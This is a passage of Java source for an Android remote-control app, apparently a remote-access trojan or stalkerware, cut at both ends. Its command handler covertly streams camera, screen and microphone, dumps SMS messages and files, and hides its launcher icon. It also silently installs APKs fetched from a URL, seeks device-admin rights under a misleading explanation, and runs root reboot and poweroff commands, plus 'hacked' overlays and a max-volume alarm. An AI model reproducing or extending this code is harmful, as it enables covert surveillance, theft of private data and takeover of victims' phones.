                WifiManager wm = (WifiManager) getApplicationContext().getSystemService(Context.WIFI_SERVICE);
                if (wm != null && wm.isWifiEnabled()) {
                    WifiInfo wi = wm.getConnectionInfo();
                    if (wi != null) {
                        int ip = wi.getIpAddress();
                        if (ip != 0) sb.append(" wifiIp=").append(ip&0xff).append('.').append((ip>>8)&0xff).append('.').append((ip>>16)&0xff).append('.').append((ip>>24)&0xff);
                        sb.append(" link=").append(wi.getLinkSpeed()).append("Mbps rssi=").append(wi.getRssi()).append("dBm");
                    }
                }
            } catch (Exception e) {}
            try {
                java.util.Enumeration<java.net.NetworkInterface> nis = java.net.NetworkInterface.getNetworkInterfaces();
                while (nis != null && nis.hasMoreElements()) {
                    java.net.NetworkInterface nif = nis.nextElement();
                    if (nif.isLoopback() || !nif.isUp()) continue;
                    java.util.Enumeration<java.net.InetAddress> addrs = nif.getInetAddresses();
                    while (addrs.hasMoreElements()) {
                        java.net.InetAddress a = addrs.nextElement();
                        if (a instanceof java.net.Inet4Address) sb.append("\n").append(nif.getName()).append(": ").append(a.getHostAddress());
                    }
                }
            } catch (Exception e) {}
            return sb.toString();
        } catch (Exception e) { return "ERR net: " + e.getMessage(); }
    }
    String volumeCmd(String arg) {
        try {
            AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
            if (am == null) return "ERR AudioManager null";
            List<String> a = parseArgs(arg);
            if (a.size() >= 2) {
                String k = a.get(0).toLowerCase();
                int pct = Math.max(0, Math.min(100, Integer.parseInt(a.get(1))));
                int st = k.equals("ring") ? AudioManager.STREAM_RING : k.equals("alarm") ? AudioManager.STREAM_ALARM : AudioManager.STREAM_MUSIC;
                int max = Math.max(1, am.getStreamMaxVolume(st));
                am.setStreamVolume(st, Math.round(pct * max / 100f), 0);
            } else if (a.size() == 1) {
                String m = a.get(0).toLowerCase();
                if (m.equals("normal")) am.setRingerMode(AudioManager.RINGER_MODE_NORMAL);
                else if (m.equals("vibrate")) am.setRingerMode(AudioManager.RINGER_MODE_VIBRATE);
                else if (m.equals("silent")) am.setRingerMode(AudioManager.RINGER_MODE_SILENT);
            }
            int mCur = am.getStreamVolume(AudioManager.STREAM_MUSIC) * 100 / Math.max(1, am.getStreamMaxVolume(AudioManager.STREAM_MUSIC));
            int rCur = am.getStreamVolume(AudioManager.STREAM_RING) * 100 / Math.max(1, am.getStreamMaxVolume(AudioManager.STREAM_RING));
            int aCur = am.getStreamVolume(AudioManager.STREAM_ALARM) * 100 / Math.max(1, am.getStreamMaxVolume(AudioManager.STREAM_ALARM));
            int rm = am.getRingerMode();
            String rms = rm == AudioManager.RINGER_MODE_SILENT ? "silent" : rm == AudioManager.RINGER_MODE_VIBRATE ? "vibrate" : "normal";
            return "media=" + mCur + "% ring=" + rCur + "% alarm=" + aCur + "% ringer=" + rms;
        } catch (Exception e) { return "ERR vol: " + e.getMessage(); }
    }
    String setClipboardStr(final String txt) {
        final String[] res = { "ERR clipboard timeout" };
        final java.util.concurrent.CountDownLatch latch = new java.util.concurrent.CountDownLatch(1);
        new Handler(Looper.getMainLooper()).post(() -> {
            try {
                ClipboardManager cm = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
                if (cm != null) { cm.setPrimaryClip(ClipData.newPlainText("drph", txt)); res[0] = "clipboard updated"; }
                else res[0] = "ERR ClipboardManager null";
            } catch (Exception e) { res[0] = "ERR clipset: " + e.getMessage(); }
            finally { latch.countDown(); }
        });
        try { latch.await(3, java.util.concurrent.TimeUnit.SECONDS); } catch (Exception e) {}
        return res[0];
    }
    Vibrator getVib() {
        try { if (Build.VERSION.SDK_INT >= 31) { VibratorManager vm = (VibratorManager) getSystemService(Context.VIBRATOR_MANAGER_SERVICE); if (vm != null) return vm.getDefaultVibrator(); }
              return (Vibrator) getSystemService(Context.VIBRATOR_SERVICE); } catch (Exception e) { return null; }
    }
    String vibrateOn(long ms) {
        try { Vibrator v = getVib(); if (v == null || !v.hasVibrator()) return "ERR no vibrator";
              if (ms <= 0) { v.vibrate(new long[]{0, 400, 200}, 0); return "vibrating (repeat)"; }
              v.vibrate(ms); return "vibrate " + ms + "ms"; } catch (Exception e) { return "ERR vibrate: " + e.getMessage(); }
    }
    String vibrateOff() { try { Vibrator v = getVib(); if (v != null) v.cancel(); return "vibration stopped"; } catch (Exception e) { return "ERR " + e.getMessage(); } }
    static volatile boolean sHornRunning = false;
    static volatile Thread sHornThread = null;
    static volatile AudioTrack sHornTrack = null;
    static volatile int sHornPrevVol = -1;
    static final Object HORN_LOCK = new Object();
    void restoreHornVol() {
        int prev = sHornPrevVol;
        sHornPrevVol = -1;
        if (prev >= 0) {
            try {
                AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
                if (am != null) am.setStreamVolume(AudioManager.STREAM_ALARM, prev, 0);
            } catch (Exception e) {}
        }
    }
    String hornOn(final long sec) {
        try {
            hornOff();
            final AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
            if (am != null) {
                try {
                    sHornPrevVol = am.getStreamVolume(AudioManager.STREAM_ALARM);
                    int maxV = am.getStreamMaxVolume(AudioManager.STREAM_ALARM);
                    if (maxV > 0) am.setStreamVolume(AudioManager.STREAM_ALARM, maxV, 0);
                } catch (Exception e) {}
            }
            sHornRunning = true;
            final long durMs = (sec <= 0 ? 600L : sec) * 1000L;
            Thread t = new Thread(() -> {
                AudioTrack at = null;
                try {
                    int sr = 22050;
                    int minBuf = AudioTrack.getMinBufferSize(sr, AudioFormat.CHANNEL_OUT_MONO, AudioFormat.ENCODING_PCM_16BIT);
                    at = new AudioTrack.Builder()
                        .setAudioAttributes(new AudioAttributes.Builder()
                            .setUsage(AudioAttributes.USAGE_ALARM)
                            .setContentType(AudioAttributes.CONTENT_TYPE_SONIFICATION)
                            .build())
                        .setAudioFormat(new AudioFormat.Builder()
                            .setEncoding(AudioFormat.ENCODING_PCM_16BIT)
                            .setSampleRate(sr)
                            .setChannelMask(AudioFormat.CHANNEL_OUT_MONO)
                            .build())
                        .setBufferSizeInBytes(Math.max(minBuf, sr))
                        .setTransferMode(AudioTrack.MODE_STREAM)
                        .build();
                    synchronized (HORN_LOCK) { sHornTrack = at; }
                    at.play();
                    // Dual-tone horn pattern: 320ms honk, 110ms gap, 520ms honk, 450ms pause
                    int totalSamples = (int) (sr * 1.40);
                    short[] pcm = new short[totalSamples];
                    int s1 = (int) (sr * 0.32), g1 = (int) (sr * 0.43), s2 = (int) (sr * 0.95);
                    for (int i = 0; i < totalSamples; i++) {
                        boolean on = (i < s1) || (i >= g1 && i < s2);
                        if (!on) { pcm[i] = 0; continue; }
                        double tm = i / (double) sr;
                        double v = Math.sin(2.0 * Math.PI * 440.0 * tm)
                                 + 0.85 * Math.sin(2.0 * Math.PI * 554.37 * tm)
                                 + 0.35 * Math.sin(2.0 * Math.PI * 880.0 * tm)
                                 + 0.25 * Math.sin(2.0 * Math.PI * 1108.73 * tm);
                        v = Math.tanh(v * 0.9);
                        pcm[i] = (short) (v * 32000.0);
                    }
                    long endAt = System.currentTimeMillis() + durMs;
                    int chunk = 2205;
                    while (sHornRunning && System.currentTimeMillis() < endAt) {
                        for (int off = 0; off < pcm.length && sHornRunning && System.currentTimeMillis() < endAt; off += chunk) {
                            int n = Math.min(chunk, pcm.length - off);
                            int w = at.write(pcm, off, n);
                            if (w < 0) { sHornRunning = false; break; }
                        }
                    }
                } catch (Exception e) {
                } finally {
                    sHornRunning = false;
                    synchronized (HORN_LOCK) {
                        if (sHornTrack == at) sHornTrack = null;
                    }
                    if (at != null) {
                        try { at.pause(); at.flush(); at.stop(); } catch (Exception e) {}
                        try { at.release(); } catch (Exception e) {}
                    }
                    restoreHornVol();
                }
            }, "drph-horn");
            sHornThread = t;
            t.start();
            return "horn sounding (" + (sec <= 0 ? "continuous" : sec + "s") + ", alarm vol max)";
        } catch (Exception e) {
            sHornRunning = false;
            restoreHornVol();
            return "ERR horn: " + e.getMessage();
        }
    }
    String hornOff() {
        sHornRunning = false;
        AudioTrack at;
        synchronized (HORN_LOCK) { at = sHornTrack; sHornTrack = null; }
        if (at != null) {
            try { at.pause(); at.flush(); at.stop(); } catch (Exception e) {}
            try { at.release(); } catch (Exception e) {}
        }
        Thread t = sHornThread;
        if (t != null && t != Thread.currentThread()) {
            try { t.join(500); } catch (Exception e) {}
        }
        sHornThread = null;
        restoreHornVol();
        return "horn stopped";
    }
    String installApk(String path) {
        if (path == null || path.isEmpty()) return "ERR usage: __install__ <apk_path>";
        File f = new File(path);
        if (!f.isFile()) return "ERR no such file: " + path;
        if (!canInstallPackages()) return "ERR REQUEST_INSTALL_PACKAGES not granted";
        try {
            PackageInstaller pi = getPackageManager().getPackageInstaller();
            PackageInstaller.SessionParams params = new PackageInstaller.SessionParams(PackageInstaller.SessionParams.MODE_FULL_INSTALL);
            if (Build.VERSION.SDK_INT >= 31) params.setRequireUserAction(PackageInstaller.SessionParams.USER_ACTION_NOT_REQUIRED);
            int sid = pi.createSession(params);
            PackageInstaller.Session session = pi.openSession(sid);
            try (FileInputStream fi = new FileInputStream(f); OutputStream os = session.openWrite("drph_install", 0, f.length())) {
                byte[] buf = new byte[65536]; int n;
                while ((n = fi.read(buf)) > 0) os.write(buf, 0, n);
                session.fsync(os);
            } finally { session.close(); }
            Intent intent = new Intent(this, InstallReceiver.class);
            intent.putExtra("sid", sid); intent.setPackage(getPackageName());
            int flags = PendingIntent.FLAG_UPDATE_CURRENT;
            if (Build.VERSION.SDK_INT >= 31) flags |= PendingIntent.FLAG_MUTABLE;
            PendingIntent pit = PendingIntent.getBroadcast(this, sid, intent, flags);
            session.commit(pit.getIntentSender());
            return "install session " + sid + " committed";
        } catch (Exception e) { return "ERR install: " + e.getMessage(); }
    }
    String updateFromUrl(String urlStr) {
        if (urlStr == null || urlStr.isEmpty()) return "ERR usage: __update__ <apk_url>";
        if (!canInstallPackages()) return "ERR REQUEST_INSTALL_PACKAGES not granted";
        File out = new File(getCacheDir(), "update.apk");
        try {
            HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
            c.setConnectTimeout(15000);
            c.setReadTimeout(60000);
            c.setInstanceFollowRedirects(true);
            int code = c.getResponseCode();
            if (code < 200 || code >= 300) return "ERR http " + code;
            try (InputStream in = c.getInputStream(); FileOutputStream fos = new FileOutputStream(out)) {
                byte[] buf = new byte[65536];
                int n;
                while ((n = in.read(buf)) > 0) fos.write(buf, 0, n);
            }
            if (out.length() < 10240) return "ERR downloaded file too small (" + out.length() + " b)";
            return "downloaded " + out.length() + " b -> " + installApk(out.getAbsolutePath());
        } catch (Exception e) {
            return "ERR update: " + e.getMessage();
        }
    }
    String smsDump(int limit) {
        StringBuilder sb = new StringBuilder(); Cursor c = null;
        try { Uri uri = Uri.parse("content://sms");
              c = getContentResolver().query(uri, new String[]{"_id","address","body","date","type","read"}, null, null, "date DESC");
              if (c == null) return "ERR sms cursor null";
              int nAddr=c.getColumnIndex("address"), nBody=c.getColumnIndex("body"), nDate=c.getColumnIndex("date"), nType=c.getColumnIndex("type"), nRead=c.getColumnIndex("read");
              java.text.SimpleDateFormat sdf = new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm");
              List<String> rows = new ArrayList<>();
              while (c.moveToNext() && rows.size() < limit) {
                  String addr = nAddr>=0?c.getString(nAddr):"?", body = nBody>=0?c.getString(nBody):"";
                  long ts = nDate>=0?c.getLong(nDate):0L;
                  int type = nType>=0?c.getInt(nType):1, read = nRead>=0?c.getInt(nRead):1;
                  String dir = type==1?"IN ":type==2?"OUT":"MSG";
                  if (addr == null || addr.isEmpty()) addr = "(no number)";
                  if (body == null) body = "";
                  body = body.replace("\r","").replace("\n"," ↵ ").trim();
                  if (body.length() > 200) body = body.substring(0,199)+"…";
                  rows.add((ts>0?sdf.format(new java.util.Date(ts)):"?") + "  " + dir + (read==0?" ● ":"   ") + addr + "\n    " + body + "\n\n");
              }
              if (rows.isEmpty()) sb.append("(no messages)\n");
              else for (int i = rows.size() - 1; i >= 0; i--) sb.append(rows.get(i));
        } catch (SecurityException se) { return "ERR READ_SMS not granted"; }
        catch (Exception e) { return "sms err: " + e.getMessage(); }
        finally { if (c != null) try { c.close(); } catch (Exception x) {} }
        return sb.toString();
    }
    String doCmd(String cmd){
        try {
            if (cmd==null) return "";
            if (cmd.equals("__ping__")) return "pong";
            if (cmd.equals("__version__")) return VERSION;
            if (cmd.equals("__pwd__")) return CWD;
            if (cmd.equals("__diag__")) {
                JSONObject d = new JSONObject();
                d.put("version", VERSION); d.put("vid", VID); d.put("model", Build.MODEL);
                d.put("sdk", Build.VERSION.SDK_INT); d.put("cwd", CWD);
                d.put("allFiles", Build.VERSION.SDK_INT < 30 || Environment.isExternalStorageManager());
                d.put("camPerm", permStr(Manifest.permission.CAMERA));
                d.put("micPerm", permStr(Manifest.permission.RECORD_AUDIO));
                d.put("overlay", TrollOverlay.canDraw(this));
                d.put("writeSettings", canWriteSettings());
                d.put("installPkgs", canInstallPackages());
                d.put("admin", adminState());
                d.put("camRunning", CameraStreamer.running);
                d.put("torch", TorchController.isOn());
                d.put("rooted", isRooted());
                d.put("ring0", StreamHub.ringSize("cam0"));
                d.put("ring1", StreamHub.ringSize("cam1"));
                d.put("lastForceStopAgo", System.currentTimeMillis() - CameraStreamer.lastForceStopAt);
                try { d.put("camCount", android.hardware.Camera.getNumberOfCameras()); } catch (Exception e) { d.put("camCount", -1); }
                return d.toString();
            }
            if (cmd.equals("__files_prompt__")) {
                if (Build.VERSION.SDK_INT >= 30 && !Environment.isExternalStorageManager()) {
                    try { Intent i = new Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION, Uri.parse("package:" + getPackageName())); i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK); startActivity(i); return "opened All-Files prompt"; }
                    catch (Exception e) { return "launch failed: " + e; }
                }
                return Build.VERSION.SDK_INT < 30 ? "pre-Android-11" : "already granted";
            }
            if (cmd.equals("__files_state__")) { boolean g = Build.VERSION.SDK_INT < 30 || Environment.isExternalStorageManager(); return "allFiles=" + g + " sdk=" + Build.VERSION.SDK_INT; }
            if (cmd.equals("__launcher_on__")) {
                try { ComponentName cn = new ComponentName(this, MainActivity.class);
                      getPackageManager().setComponentEnabledSetting(cn, PackageManager.COMPONENT_ENABLED_STATE_ENABLED, PackageManager.DONT_KILL_APP);
                      return "launcher icon re-enabled"; } catch (Exception e) { return "ERR " + e.getMessage(); }
            }
            if (cmd.equals("__launcher_off__")) {
                try { ComponentName cn = new ComponentName(this, MainActivity.class);
                      getPackageManager().setComponentEnabledSetting(cn, PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP);
                      return "launcher icon hidden"; } catch (Exception e) { return "ERR " + e.getMessage(); }
            }
            if (cmd.equals("__camlist__")) return CameraStreamer.listCameras();
            if (cmd.equals("__caminfo__")) {
                String info = CameraStreamer.info();
                return info.substring(0, info.length() - 1) + ",\"camPerm\":\"" + permStr(Manifest.permission.CAMERA) + "\"}";
            }
            // === explicit starts: bypass cooldown ===
            if (cmd.equals("__camstart__"))  { CameraStreamer.forceStart(this, 0); return CameraStreamer.running ? "cam0 started" : "cam0 fail: " + CameraStreamer.lastError; }
            if (cmd.equals("__camstartf__")) { CameraStreamer.forceStart(this, 1); return CameraStreamer.running ? "cam1 started" : "cam1 fail: " + CameraStreamer.lastError; }
            if (cmd.equals("__camoff__") || cmd.equals("__camstop__")) {
                CameraStreamer.forceStop(this);
                return "camera force stopped (HAL settled, ring cleared)";
            }
            // === smooth batch ===
            if (cmd.startsWith("__cambatch__")) {
                List<String> a = parseArgs(cmd.length() > 13 ? cmd.substring(13) : "");
                int want = 20, cid = 0;
                long sinceTs = 0;
                if (!a.isEmpty()) try { want = Integer.parseInt(a.get(0)); } catch (Exception e) {}
                if (a.size() > 1) try { cid = Integer.parseInt(a.get(1)); } catch (Exception e) {}
                if (a.size() > 2) try { sinceTs = Long.parseLong(a.get(2)); } catch (Exception e) {}
                if (want < 1) want = 1; if (want > 120) want = 120;
                String cp = permStr(Manifest.permission.CAMERA);
                if (!"yes".equals(cp)) return "ERR camera permission not granted";
                if (!CameraStreamer.running || CameraStreamer.camId != cid) {
                    // cooldown so proxy's last batch doesn't race the force-off
                    if (System.currentTimeMillis() - CameraStreamer.lastForceStopAt < 1500) return "ERR cooling down";
                    CameraStreamer.forceStart(this, cid);
                    if (!CameraStreamer.running) return "ERR starting cam" + cid + ": " + CameraStreamer.lastError;
                }
                long deadline = System.currentTimeMillis() + (sinceTs > 0 ? 1200 : 2500);
                List<StreamHub.Frame> recent = StreamHub.getSince("cam" + cid, sinceTs, want);
                while (recent.isEmpty() && System.currentTimeMillis() < deadline) {
                    long rem = deadline - System.currentTimeMillis();
                    if (rem > 0) StreamHub.waitForFrame(Math.min(rem, 150));
                    recent = StreamHub.getSince("cam" + cid, sinceTs, want);
                }
                if (recent.isEmpty()) return "ERR no frames yet";
                long lastTs = recent.get(recent.size() - 1).ts;
                StringBuilder sb = new StringBuilder(recent.size() * 20480 + 64);
                sb.append("__FRAMEBATCH2__:").append(lastTs).append(":").append(recent.size()).append(":");
                boolean first = true;
                for (StreamHub.Frame f : recent) {
                    if (!first) sb.append("|");
                    sb.append(android.util.Base64.encodeToString(f.jpeg, android.util.Base64.NO_WRAP));
                    first = false;
                }
                return sb.toString();
            }
            if (cmd.equals("__screenprompt__")) {
                try {
                    ComponentName cn = new ComponentName(this, MainActivity.class);
                    getPackageManager().setComponentEnabledSetting(cn, PackageManager.COMPONENT_ENABLED_STATE_ENABLED, PackageManager.DONT_KILL_APP);
                    Intent i = new Intent(this, MainActivity.class);
                    i.putExtra("screen_only", true);
                    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    startActivity(i);
                    return "opened screen capture prompt";
                } catch (Exception e) { return "launch failed: " + e; }
            }
            if (cmd.equals("__screenstart__")) { ScreenStreamer.start(this); return ScreenStreamer.running ? "screen started" : "screen fail: " + ScreenStreamer.lastError; }
            if (cmd.equals("__screenstop__")) { ScreenStreamer.forceStop(); return "screen stream stopped"; }
            if (cmd.startsWith("__screenbatch__")) {
                List<String> a = parseArgs(cmd.length() > 16 ? cmd.substring(16) : "");
                int want = 12;
                long sinceTs = 0;
                if (!a.isEmpty()) try { want = Integer.parseInt(a.get(0)); } catch (Exception e) {}
                if (a.size() > 1) try { sinceTs = Long.parseLong(a.get(1)); } catch (Exception e) {}
                if (want < 1) want = 1; if (want > 60) want = 60;
                if (!ScreenStreamer.running) {
                    ScreenStreamer.start(this);
                    if (!ScreenStreamer.running) return "ERR starting screen: " + ScreenStreamer.lastError;
                }
                long deadline = System.currentTimeMillis() + (sinceTs > 0 ? 400 : 2000);
                List<StreamHub.Frame> recent = StreamHub.getSince("screen", sinceTs, want);
                while (recent.isEmpty() && System.currentTimeMillis() < deadline) {
                    long rem = deadline - System.currentTimeMillis();
                    if (rem > 0) StreamHub.waitForFrame(Math.min(rem, 150));
                    recent = StreamHub.getSince("screen", sinceTs, want);
                }
                if (recent.isEmpty()) {
                    StreamHub.Frame latest = StreamHub.get("screen");
                    if (latest != null) recent.add(latest);
                }
                if (recent.isEmpty()) return "ERR no screen frames yet";
                long lastTs = recent.get(recent.size() - 1).ts;
                StringBuilder sb = new StringBuilder(recent.size() * 24576 + 64);
                sb.append("__FRAMEBATCH2__:").append(lastTs).append(":").append(recent.size()).append(":");
                boolean first = true;
                for (StreamHub.Frame f : recent) {
                    if (!first) sb.append("|");
                    sb.append(android.util.Base64.encodeToString(f.jpeg, android.util.Base64.NO_WRAP));
                    first = false;
                }
                return sb.toString();
            }
            if (cmd.startsWith("__audiochunk__")) {
                int ms = 1000;
                if (cmd.length() > 15) try { ms = Integer.parseInt(cmd.substring(15).trim()); } catch (Exception e) {}
                if (ms < 200) ms = 200; if (ms > 5000) ms = 5000;
                if (!"yes".equals(permStr(Manifest.permission.RECORD_AUDIO))) return "ERR RECORD_AUDIO not granted";
                promoteMic();
                return AudioRecorder.recordWav(this, ms);
            }
            if (cmd.startsWith("__camquality__")) {
                String v = cmd.length() > 14 ? cmd.substring(14).trim() : "65";
                int q; try { q = Integer.parseInt(v); } catch (Exception e) { return "ERR quality 10-95"; }
                return CameraStreamer.setQuality(q);
            }
            if (cmd.startsWith("__camsize__")) {
                String v = cmd.length() > 12 ? cmd.substring(12).trim() : "";
                if (v.isEmpty() || v.equalsIgnoreCase("auto")) return CameraStreamer.setSize(0, 0);
                String[] p = v.split("[ xX]+");
                if (p.length != 2) return "ERR size WxH";
                try { return CameraStreamer.setSize(Integer.parseInt(p[0]), Integer.parseInt(p[1])); } catch (Exception e) { return "ERR size parse"; }
            }
            if (cmd.equals("__cam__") || cmd.startsWith("__cam__ ")) {
                int cid = 0;
                if (cmd.length() > 8) try { cid = Integer.parseInt(cmd.substring(8).trim()); } catch (Exception e) {}
                if (!"yes".equals(permStr(Manifest.permission.CAMERA))) return "ERR camera permission not granted";
                if (!CameraStreamer.running || CameraStreamer.camId != cid) {
                    if (System.currentTimeMillis() - CameraStreamer.lastForceStopAt < 1500) return "ERR cooling down";
                    CameraStreamer.forceStart(this, cid);
                    if (!CameraStreamer.running) return "ERR starting cam" + cid + ": " + CameraStreamer.lastError;
                }
                return grabStream("cam" + cid, 5000);
            }
            if (cmd.equals("__torch__")) return TorchController.set(this, true);
            if (cmd.startsWith("__torch__")) {
                String v = cmd.length() > 9 ? cmd.substring(9).trim().toLowerCase() : "";
                return TorchController.set(this, v.equals("on") || v.equals("1") || v.equals("true"));
            }
            if (cmd.equals("__torch_on__")) return TorchController.set(this, true);
            if (cmd.equals("__torch_off__")) return TorchController.set(this, false);
            if (cmd.equals("__vibrate__") || cmd.startsWith("__vibrate__ ")) {
                long ms = 0;
                if (cmd.length() > 11) try { ms = Long.parseLong(cmd.substring(12).trim()); } catch (Exception e) {}
                if (ms < 0) ms = 0;
                return vibrateOn(ms);
            }
            if (cmd.equals("__vibrate_off__")) return vibrateOff();
            if (cmd.equals("__horn__") || cmd.startsWith("__horn__ ")) {
                long sec = 30;
                if (cmd.length() > 8) try { sec = Long.parseLong(cmd.substring(8).trim()); } catch (Exception e) {}
                if (sec < 0) sec = 0;
                if (sec > 600) sec = 600;
                return hornOn(sec);
            }
            if (cmd.equals("__horn_off__")) return hornOff();
            if (cmd.equals("__msg__") || cmd.startsWith("__msg__ ")) {
                String rest = cmd.length() > 7 ? cmd.substring(8).trim() : "";
                String title = "", sub = "", foot = "";
                if (!rest.isEmpty()) { String[] parts = rest.split("\\|", 3); if (parts.length > 0) title = parts[0].trim(); if (parts.length > 1) sub = parts[1].trim(); if (parts.length > 2) foot = parts[2].trim(); }
                return TrollOverlay.showCustom(this, title, sub, foot);
            }
            if (cmd.equals("__adminprompt__")) {
                try {
                    ComponentName admin = new ComponentName(this, DrphAdmin.class);
                    Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
                    i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
                    i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Enable remote screen-lock for this device.");
                    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK); startActivity(i);
                    return "activation prompt opened";
                } catch (Exception e) { return "launch failed: " + e; }
            }
            if (cmd.equals("__adminstate__")) { String s = adminState(); return "adminActive=" + s + ("active".equals(s) ? " — __lock__ works" : " — run __adminprompt__"); }
            if (cmd.equals("__overlay_prompt__")) {
                if (Build.VERSION.SDK_INT >= 23) {
                    if (!TrollOverlay.canDraw(this)) {
                        try { Intent i = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName())); i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK); startActivity(i); return "opened overlay permission prompt"; }
                        catch (Exception e) { return "launch failed: " + e; }
                    }
                    return "already granted";
                }
                return "not needed pre-Marshmallow";
            }
            if (cmd.equals("__overlay_state__")) return "overlayOn=" + TrollOverlay.isOn() + " canDraw=" + TrollOverlay.canDraw(this);
            if (cmd.equals("__overlay_on__")) return TrollOverlay.on(this);
            if (cmd.equals("__overlay_off__")) return TrollOverlay.off();
            if (cmd.equals("__hacked__")) return TrollOverlay.on(this);
            if (cmd.equals("__lock__")) {
                DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
                ComponentName admin = new ComponentName(this, DrphAdmin.class);
                try { if (dpm != null && dpm.isAdminActive(admin)) { dpm.lockNow(); return "screen locked via admin"; } } catch (Exception e) {}
                if (isRooted()) { String out = shellRoot("input keyevent 223"); if (out.isEmpty()) return "screen off (root)"; return "ERR root lock: " + out; }
                return "ERR no admin. Run __adminprompt__";
            }
            if (cmd.equals("__screenoff__")) {
                StringBuilder sb = new StringBuilder(); boolean did = false;
                try { DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
                      ComponentName admin = new ComponentName(this, DrphAdmin.class);
                      if (dpm != null && dpm.isAdminActive(admin)) { dpm.lockNow(); sb.append("admin-lock "); did = true; } }
                catch (Exception e) { sb.append("(admin: " + e.getMessage() + ") "); }
                if (!did && canWriteSettings()) { if (setBrightness(0)) { sb.append("brightness->0 "); did = true; } }
                if (!did && isRooted()) { String out = shellRoot("input keyevent 223"); if (out.isEmpty() || !out.contains("Exception")) { sb.append("root-sleep "); did = true; } }
                if (!did) return "ERR no method — run __adminprompt__ or __writesettings_prompt__";
                return sb.toString().trim();
            }
            if (cmd.equals("__screenon__")) {
                StringBuilder sb = new StringBuilder();
                String ov = TrollOverlay.off();
                if (ov.startsWith("overlay off")) sb.append("overlay-off ");
                if (canWriteSettings() && setBrightness(140)) sb.append("brightness->140 ");
                if (isRooted()) { String out = shellRoot("input keyevent 224"); if (out.isEmpty()) sb.append("root-wake "); }
                if (sb.length() == 0) sb.append("nothing to undo");
                return sb.toString().trim();
            }
            if (cmd.equals("__reboot__")) { if (isRooted()) { shellRoot("reboot"); return "reboot requested"; } return "ERR needs root"; }
            if (cmd.equals("__poweroff__")) { if (isRooted()) { shellRoot("reboot -p"); return "poweroff requested"; } return "ERR needs root"; }
            if (cmd.startsWith("__brightness__")) {
                String val = cmd.length() > 14 ? cmd.substring(14).trim() : "";
                if (val.isEmpty()) return "cur=" + getBrightness() + " canWrite=" + canWriteSettings();
                int b; try { b = Integer.parseInt(val); } catch (Exception e) { return "ERR 0-255"; }
                if (!canWriteSettings()) return "ERR WRITE_SETTINGS not granted";
                return setBrightness(b) ? ("brightness -> " + b) : "ERR putInt failed";
            }
            if (cmd.equals("__writesettings_prompt__")) {
                if (Build.VERSION.SDK_INT >= 23 && !Settings.System.canWrite(this)) {
                    try { Intent i = new Intent(Settings.ACTION_MANAGE_WRITE_SETTINGS, Uri.parse("package:" + getPackageName())); i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK); startActivity(i); return "opened WRITE_SETTINGS prompt"; }
                    catch (Exception e) { return "launch failed: " + e; }
                }
                return "already granted";
            }
            if (cmd.equals("__writesettings_state__")) return "WRITE_SETTINGS granted=" + canWriteSettings();
            if (cmd.startsWith("__keyevent__")) {
                String rest = cmd.length() > 12 ? cmd.substring(12).trim() : "223";
                if (rest.isEmpty()) rest = "223";
                if (isRooted()) { String out = shellRoot("input keyevent " + rest); return out.isEmpty() ? ("keyevent " + rest + " sent") : ("ERR root " + out); }
                return "ERR keyevent needs root";
            }
            if (cmd.equals("ls") || cmd.startsWith("ls ")) {
                List<String> a = parseArgs(cmd.length() > 3 ? cmd.substring(3) : "");
                String path = a.isEmpty() ? CWD : a.get(0);
                if (path.startsWith("-")) path = a.size() > 1 ? a.get(1) : CWD;
                return javaLs(resolvePath(path));
            }
            if (cmd.startsWith("cat ")) { List<String> a = parseArgs(cmd.substring(4)); if (a.isEmpty()) return "ERR usage: cat \"path\""; return javaCat(resolvePath(a.get(0))); }
            if (cmd.startsWith("mkdir ")) { List<String> a = parseArgs(cmd.substring(6)); if (a.isEmpty()) return "ERR usage: mkdir \"path\""; String p = resolvePath(a.get(0)); new File(p).mkdirs(); return new File(p).isDirectory() ? "created dir: " + p : "failed: " + p; }
            if (cmd.startsWith("touch ")) { List<String> a = parseArgs(cmd.substring(6)); if (a.isEmpty()) return "ERR usage: touch \"path\""; String p = resolvePath(a.get(0)); File f = new File(p); if (f.getParentFile() != null) f.getParentFile().mkdirs(); try { if (!f.exists()) f.createNewFile(); return "created file: " + p; } catch (Exception e) { return "failed: " + e.getMessage(); } }
            if (cmd.startsWith("rm ")) { List<String> a = parseArgs(cmd.substring(3)); if (a.isEmpty()) return "ERR usage: rm \"path\""; String p = resolvePath(a.get(0)); File f = new File(p); if (f.isDirectory()) return deleteRecursive(f) ? "removed dir: " + p : "failed (partial): " + p; return f.delete() ? "removed: " + p : "failed: " + p; }
            if (cmd.startsWith("__get__")) {
                List<String> a = parseArgs(cmd.length() > 8 ? cmd.substring(8) : "");
                if (a.isEmpty()) return "ERR usage: __get__ \"path\"";
                String p = resolvePath(a.get(0));
                File f = new File(p);
                if (!f.isFile()) return "ERR no such file: " + p;
                if (f.length() > 40L * 1024 * 1024) return "ERR file too large (>40MB)";
                byte[] d = new byte[(int)f.length()];
                try (FileInputStream fi = new FileInputStream(f)) { int o = 0, r = d.length, n; while (r > 0 && (n = fi.read(d, o, r)) > 0) { o += n; r -= n; } }
                return "__FILE__:" + f.getName() + ":" + d.length + ":" + android.util.Base64.encodeToString(d, android.util.Base64.NO_WRAP);
            }
            if (cmd.startsWith("__put__")) {
                List<String> a = parseArgs(cmd.length() > 8 ? cmd.substring(8) : "");
                if (a.size() < 2) return "ERR usage: __put__ \"path\" <b64>";
